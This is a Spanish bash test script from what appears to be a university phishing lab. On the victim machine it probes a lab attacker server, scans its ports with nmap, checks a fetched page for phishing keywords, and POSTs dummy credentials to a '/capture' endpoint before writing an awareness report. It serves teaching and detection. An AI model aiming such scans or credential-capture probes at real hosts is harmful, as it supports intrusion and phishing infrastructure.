#!/bin/bash
# auto_tests.sh
# Script de pruebas automáticas para análisis de phishing
# Para máquina víctima - Fines educativos

set -e

# ==============================================
# CONFIGURACIÓN
# ==============================================

# Colores para output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
NC='\033[0m' # No Color

# Direcciones IP
ATTACKER_IP="172.30.0.10"
VICTIM_IP="172.30.0.20"

# Directorios
RESULTS_DIR="/opt/results"
LOGS_DIR="/opt/logs"
CONFIG_DIR="/opt/config"

# Archivos de salida
TEST_LOG="$LOGS_DIR/auto_tests_$(date +%Y%m%d_%H%M%S).log"
REPORT_FILE="$RESULTS_DIR/test_report_$(date +%Y%m%d_%H%M%S).md"
JSON_RESULTS="$RESULTS_DIR/test_results_$(date +%Y%m%d_%H%M%S).json"

# ==============================================
# FUNCIONES DE UTILIDAD
# ==============================================

# Función para inicializar entorno
initialize_test_environment() {
    echo -e "${BLUE}[*] Inicializando entorno de pruebas...${NC}"
    
    # Crear directorios necesarios
    mkdir -p $RESULTS_DIR $LOGS_DIR $CONFIG_DIR
    
    # Crear archivo de log
    echo "=== PRUEBAS AUTOMÁTICAS DE PHISHING ===" > $TEST_LOG
    echo "Fecha: $(date)" >> $TEST_LOG
    echo "Atacante: $ATTACKER_IP" >> $TEST_LOG
    echo "Víctima: $VICTIM_IP" >> $TEST_LOG
    echo "Modo: Educativo" >> $TEST_LOG
    echo "=====================================" >> $TEST_LOG
    
    # Inicializar JSON de resultados
    echo '{"test_suite": "auto_phishing_tests", "date": "'$(date -Iseconds)'", "tests": []}' > $JSON_RESULTS
    
    echo -e "${GREEN}[+] Entorno inicializado${NC}"
}

# Función para loguear resultados
log_result() {
    local test_name="$1"
    local status="$2"
    local message="$3"
    local details="$4"
    
    # Log en texto plano
    echo "[$(date '+%H:%M:%S')] $test_name: $status - $message" >> $TEST_LOG
    
    # Log en JSON
    local json_entry=$(jq -n \
        --arg name "$test_name" \
        --arg status "$status" \
        --arg message "$message" \
        --arg details "$details" \
        --arg timestamp "$(date -Iseconds)" \
        '{name: $name, status: $status, message: $message, details: $details, timestamp: $timestamp}')
    
    jq --argjson entry "$json_entry" '.tests += [$entry]' $JSON_RESULTS > "${JSON_RESULTS}.tmp"
    mv "${JSON_RESULTS}.tmp" $JSON_RESULTS
    
    # Output en color
    if [ "$status" = "PASS" ]; then
        echo -e "${GREEN}[✓] $test_name: $message${NC}"
    elif [ "$status" = "WARN" ]; then
        echo -e "${YELLOW}[!] $test_name: $message${NC}"
    else
        echo -e "${RED}[✗] $test_name: $message${NC}"
    fi
}

# Función para verificar conectividad básica
test_connectivity() {
    echo -e "${CYAN}[*] Ejecutando prueba de conectividad...${NC}"
    
    # Test 1: Ping al atacante
    if ping -c 3 $ATTACKER_IP > /dev/null 2>&1; then
        log_result "ping_attacker" "PASS" "Conectividad con atacante establecida" "ping exitoso"
    else
        log_result "ping_attacker" "FAIL" "No hay conectividad con el atacante" "ping fallido"
    fi
    
    # Test 2: Resolución DNS local
    if getent hosts $ATTACKER_IP > /dev/null 2>&1; then
        log_result "dns_resolution" "PASS" "Resolución DNS funcionando" "host encontrado"
    else
        log_result "dns_resolution" "WARN" "Resolución DNS limitada" "usando IP directa"
    fi
    
    # Test 3: Interfaces de red
    local interfaces=$(ip addr show | grep -c "inet ")
    log_result "network_interfaces" "PASS" "$interfaces interfaces de red detectadas" "$(ip addr show | grep 'inet ')"
}

# Función para analizar servidor web del atacante
test_web_server() {
    echo -e "${CYAN}[*] Analizando servidor web del atacante...${NC}"
    
    # Test 4: Puerto HTTP (80)
    if timeout 3 curl -s -I "http://$ATTACKER_IP:80" > /dev/null 2>&1; then
        local http_headers=$(timeout 3 curl -s -I "http://$ATTACKER_IP:80" | head -10)
        log_result "http_port_80" "PASS" "Servidor HTTP activo en puerto 80" "$http_headers"
    else
        log_result "http_port_80" "FAIL" "Servidor HTTP no responde en puerto 80" "timeout o rechazo de conexión"
    fi
    
    # Test 5: Puerto alternativo (8080)
    if timeout 3 curl -s -I "http://$ATTACKER_IP:8080" > /dev/null 2>&1; then
        local http_headers=$(timeout 3 curl -s -I "http://$ATTACKER_IP:8080" | head -10)
        log_result "http_port_8080" "PASS" "Servidor HTTP activo en puerto 8080" "$http_headers"
    else
        log_result "http_port_8080" "WARN" "Servidor HTTP no responde en puerto 8080" "puerto no abierto"
    fi
    
    # Test 6: Obtener página principal
    if timeout 5 curl -s "http://$ATTACKER_IP:80" > /tmp/test_page.html 2>&1; then
        local page_size=$(stat -c%s "/tmp/test_page.html")
        local is_html=$(file -b /tmp/test_page.html | grep -i html || echo "unknown")
        
        log_result "webpage_fetch" "PASS" "Página web obtenida ($page_size bytes)" "Tipo: $is_html"
        
        # Analizar contenido básico
        if grep -qi "form" /tmp/test_page.html; then
            log_result "webpage_analysis" "WARN" "Página contiene formularios" "posible página de login"
        fi
        
        if grep -qi "password" /tmp/test_page.html; then
            log_result "password_field_detected" "WARN" "Campo de contraseña detectado" "posible página de phishing"
        fi
    else
        log_result "webpage_fetch" "FAIL" "No se pudo obtener la página web" "error en curl"
    fi
}

# Función para análisis de seguridad básico
test_security_analysis() {
    echo -e "${CYAN}[*] Realizando análisis de seguridad básico...${NC}"
    
    # Test 7: Escaneo básico de puertos
    if command -v nmap > /dev/null 2>&1; then
        echo -e "${YELLOW}[*] Escaneando puertos del atacante (puede tomar unos segundos)...${NC}"
        local scan_result=$(nmap -sS -T4 -F $ATTACKER_IP 2>/dev/null | grep -E "^[0-9]+\/")
        
        if [ -n "$scan_result" ]; then
            local open_ports=$(echo "$scan_result" | wc -l)
            log_result "port_scan" "PASS" "$open_ports puertos abiertos detectados" "$scan_result"
        else
            log_result "port_scan" "WARN" "Escaneo de puertos no disponible o sin resultados" "nmap puede estar bloqueado"
        fi
    else
        log_result "port_scan" "SKIP" "nmap no disponible para escaneo de puertos" "herramienta no instalada"
    fi
    
    # Test 8: Verificar certificados SSL (si aplica)
    if timeout 3 openssl s_client -connect $ATTACKER_IP:443 -servername $ATTACKER_IP < /dev/null 2>/dev/null | grep -q "BEGIN CERTIFICATE"; then
        local cert_info=$(timeout 3 openssl s_client -connect $ATTACKER_IP:443 -servername $ATTACKER_IP < /dev/null 2>&1 | grep -A1 "subject\|issuer")
        log_result "ssl_certificate" "PASS" "Certificado SSL presente" "$cert_info"
    else
        log_result "ssl_certificate" "WARN" "No hay certificado SSL en puerto 443" "HTTP sin encriptación"
    fi
    
    # Test 9: Headers de seguridad (si HTTP está disponible)
    if timeout 3 curl -s -I "http://$ATTACKER_IP:80" | grep -i "security\|x-" > /dev/null 2>&1; then
        local security_headers=$(timeout 3 curl -s -I "http://$ATTACKER_IP:80" | grep -i "security\|x-\|content-security")
        log_result "security_headers" "INFO" "Algunos headers de seguridad detectados" "$security_headers"
    else
        log_result "security_headers" "WARN" "No se detectaron headers de seguridad" "configuración básica de servidor"
    fi
}

# Función para simulación de ataque controlado
test_phishing_simulation() {
    echo -e "${CYAN}[*] Ejecutando simulación de ataque controlado...${NC}"
    
    # Test 10: Simular acceso a página phishing
    local test_data="username=test_user_edu&password=TestPassword123!"
    
    echo -e "${YELLOW}[*] Enviando datos de prueba al servidor atacante...${NC}"
    echo -e "${RED}⚠️  ADVERTENCIA: Esto es una simulación con datos de prueba ⚠️${NC}"
    
    local response=$(timeout 5 curl -s -X POST "http://$ATTACKER_IP:80/capture" \
        -H "Content-Type: application/x-www-form-urlencoded" \
        -d "$test_data" \
        -w "\n%{http_code}")
    
    local http_code=$(echo "$response" | tail -1)
    local response_body=$(echo "$response" | head -n -1)
    
    if [ "$http_code" = "200" ] || [ "$http_code" = "302" ]; then
        log_result "phishing_simulation" "PASS" "Simulación completada (HTTP $http_code)" "datos de prueba enviados"
        
        # Analizar respuesta
        if echo "$response_body" | grep -qi "educat\|simul\|prueba"; then
            log_result "response_analysis" "INFO" "Respuesta parece ser educativa" "confirmación de simulación"
        fi
    else
        log_result "phishing_simulation" "WARN" "Simulación con respuesta inesperada (HTTP $http_code)" "posible error en el servidor"
    fi
    
    # Test 11: Verificar redirecciones
    local redirect_check=$(timeout 5 curl -s -I -L "http://$ATTACKER_IP:80" | grep -i "^location:\|^http/" | head -5)
    
    if [ -n "$redirect_check" ]; then
        log_result "redirect_analysis" "WARN" "Se detectaron redirecciones" "$redirect_check"
    else
        log_result "redirect_analysis" "PASS" "Sin redirecciones detectadas" "comportamiento normal"
    fi
}

# Función para análisis de contenido
test_content_analysis() {
    echo -e "${CYAN}[*] Analizando contenido de páginas...${NC}"
    
    # Test 12: Buscar patrones de phishing
    local patterns=("login" "password" "account" "verify" "secure" "update" "bank")
    local found_patterns=()
    
    if [ -f "/tmp/test_page.html" ]; then
        local page_content=$(cat /tmp/test_page.html | tr '[:upper:]' '[:lower:]')
        
        for pattern in "${patterns[@]}"; do
            if echo "$page_content" | grep -qi "$pattern"; then
                found_patterns+=("$pattern")
            fi
        done
        
        if [ ${#found_patterns[@]} -gt 0 ]; then
            log_result "phishing_patterns" "WARN" "Patrones de phishing detectados: ${found_patterns[*]}" "análisis automático de contenido"
        else
            log_result "phishing_patterns" "PASS" "No se detectaron patrones de phishing comunes" "contenido limpio"
        fi
        
        # Test 13: Buscar scripts maliciosos
        local script_count=$(grep -c "<script" /tmp/test_page.html)
        if [ "$script_count" -gt 3 ]; then
            log_result "javascript_analysis" "WARN" "$script_count scripts JavaScript detectados" "posible comportamiento dinámico"
        fi
    else
        log_result "content_analysis" "SKIP" "No hay contenido para analizar" "página no descargada previamente"
    fi
}

# Función para generar reporte
generate_report() {
    echo -e "${CYAN}[*] Generando reporte de pruebas...${NC}"
    
    # Calcular estadísticas
    local total_tests=$(jq '.tests | length' $JSON_RESULTS)
    local passed_tests=$(jq '.tests | map(select(.status == "PASS")) | length' $JSON_RESULTS)
    local failed_tests=$(jq '.tests | map(select(.status == "FAIL")) | length' $JSON_RESULTS)
    local warning_tests=$(jq '.tests | map(select(.status == "WARN")) | length' $JSON_RESULTS)
    
    # Generar reporte Markdown
    cat > $REPORT_FILE << EOF
# Reporte de Pruebas Automáticas - Análisis de Phishing

## Información del Test
- **Fecha:** $(date)
- **Atacante:** $ATTACKER_IP
- **Víctima:** $VICTIM_IP
- **Entorno:** Docker Lab Universitario
- **Propósito:** Investigación educativa sobre técnicas de phishing

## Resumen Ejecutivo
- **Total de pruebas:** $total_tests
- **Pruebas exitosas:** $passed_tests
- **Pruebas fallidas:** $failed_tests
- **Advertencias:** $warning_tests

## Detalle de Pruebas

### 1. Conectividad de Red
$(jq -r '.tests[] | select(.name | test("ping|dns|network")) | "- **\(.name)**: \(.status) - \(.message)"' $JSON_RESULTS)

### 2. Servidor Web
$(jq -r '.tests[] | select(.name | test("http|webpage")) | "- **\(.name)**: \(.status) - \(.message)"' $JSON_RESULTS)

### 3. Análisis de Seguridad
$(jq -r '.tests[] | select(.name | test("port|ssl|security")) | "- **\(.name)**: \(.status) - \(.message)"' $JSON_RESULTS)

### 4. Simulación de Phishing
$(jq -r '.tests[] | select(.name | test("phishing|redirect")) | "- **\(.name)**: \(.status) - \(.message)"' $JSON_RESULTS)

### 5. Análisis de Contenido
$(jq -r '.tests[] | select(.name | test("pattern|javascript|content")) | "- **\(.name)**: \(.status) - \(.message)"' $JSON_RESULTS)

## Hallazgos Principales

### Indicadores Detectados
$(jq -r '.tests[] | select(.status == "WARN" or .status == "FAIL") | "- \(.name): \(.message)"' $JSON_RESULTS | head -10)

### Recomendaciones Educativas
1. **Verificación de URLs:** Siempre verifique la URL antes de introducir credenciales
2. **HTTPS:** Busque el candado verde en la barra de direcciones
3. **Formularios sospechosos:** Desconfíe de formularios que pidan datos personales inesperadamente
4. **Redirecciones:** Preste atención a las redirecciones automáticas
5. **Contenido dinámico:** Tenga cuidado con páginas con mucho JavaScript

## Conclusión
Esta prueba demuestra técnicas comunes de phishing en un entorno controlado. Los resultados muestran la importancia de:

1. **Concienciación del usuario:** Reconocer páginas fraudulentas
2. **Herramientas técnicas:** Uso de antivirus y filtros web
3. **Educación continua:** Formación en seguridad informática

## Archivos Generados
- **Log completo:** $(basename $TEST_LOG)
- **Resultados JSON:** $(basename $JSON_RESULTS)
- **Página descargada:** /tmp/test_page.html

## Declaración Ética
⚠️ **ESTAS PRUEBAS FUERON REALIZADAS EN UN ENTORNO CONTROLADO**
- Solo para investigación educativa
- Sin datos personales reales
- Con consentimiento informado
- Bajo supervisión académica

---
*Reporte generado automáticamente por auto_tests.sh*
*Proyecto universitario - Seguridad Informática*
EOF
    
    echo -e "${GREEN}[+] Reporte generado: $REPORT_FILE${NC}"
    echo -e "${GREEN}[+] Log completo: $TEST_LOG${NC}"
    echo -e "${GREEN}[+] Resultados JSON: $JSON_RESULTS${NC}"
}

# Función para mostrar resumen
show_summary() {
    echo -e "${BLUE}"
    echo "════════════════════════════════════════════════════════════════"
    echo "                 RESUMEN DE PRUEBAS AUTOMÁTICAS                 "
    echo "════════════════════════════════════════════════════════════════"
    echo -e "${NC}"
    
    local total_tests=$(jq '.tests | length' $JSON_RESULTS)
    local passed_tests=$(jq '.tests | map(select(.status == "PASS")) | length' $JSON_RESULTS)
    local failed_tests=$(jq '.tests | map(select(.status == "FAIL")) | length' $JSON_RESULTS)
    local warning_tests=$(jq '.tests | map(select(.status == "WARN")) | length' $JSON_RESULTS)
    
    echo -e "${CYAN}📊 Estadísticas:${NC}"
    echo "  Total de pruebas: $total_tests"
    echo -e "  ${GREEN}✓ Exitosas: $passed_tests${NC}"
    echo -e "  ${RED}✗ Fallidas: $failed_tests${NC}"
    echo -e "  ${YELLOW}⚠️  Advertencias: $warning_tests${NC}"
    echo ""
    
    echo -e "${CYAN}🎓 Hallazgos educativos:${NC}"
    jq -r '.tests[] | select(.status == "WARN") | "  • \(.message)"' $JSON_RESULTS | head -5
    
    echo ""
    echo -e "${YELLOW}📁 Archivos generados:${NC}"
    echo "  Reporte: $REPORT_FILE"
    echo "  Logs: $TEST_LOG"
    echo "  Datos: $JSON_RESULTS"
    
    echo -e "${BLUE}"
    echo "════════════════════════════════════════════════════════════════"
    echo -e "${NC}"
}

# Función principal
main() {
    # Mostrar banner
    echo -e "${BLUE}"
    echo "╔══════════════════════════════════════════════════════════════╗"
    echo "║             PRUEBAS AUTOMÁTICAS DE PHISHING                  ║"
    echo "║                (Máquina Víctima - Educativo)                 ║"
    echo "╚══════════════════════════════════════════════════════════════╝"
    echo -e "${NC}"
    
    echo -e "${YELLOW}⚠️  ADVERTENCIA: Este sistema es para fines educativos ⚠️${NC}"
    echo "  Todas las pruebas usan datos de prueba"
    echo "  No se atacan sistemas reales"
    echo "  Actividad registrada para investigación"
    echo ""
    
    # Inicializar entorno
    initialize_test_environment
    
    # Ejecutar pruebas
    test_connectivity
    test_web_server
    test_security_analysis
    test_phishing_simulation
    test_content_analysis
    
    # Generar reporte
    generate_report
    
    # Mostrar resumen
    show_summary
    
    echo -e "${GREEN}✅ Pruebas automáticas completadas${NC}"
    echo -e "${YELLOW}📚 Revise los archivos generados para el análisis educativo${NC}"
}

# Verificar dependencias
check_dependencies() {
    local deps=("curl" "jq" "ping")
    local missing_deps=()
    
    for dep in "${deps[@]}"; do
        if ! command -v $dep > /dev/null 2>&1; then
            missing_deps+=("$dep")
        fi
    done
    
    if [ ${#missing_deps[@]} -gt 0 ]; then
        echo -e "${RED}[!] Dependencias faltantes: ${missing_deps[*]}${NC}"
        echo -e "${YELLOW}[*] Instale con: apt-get install ${missing_deps[*]}${NC}"
        return 1
    fi
    
    return 0
}

# Punto de entrada
if check_dependencies; then
    main
else
    echo -e "${RED}[!] No se pueden ejecutar las pruebas${NC}"
    exit 1
fi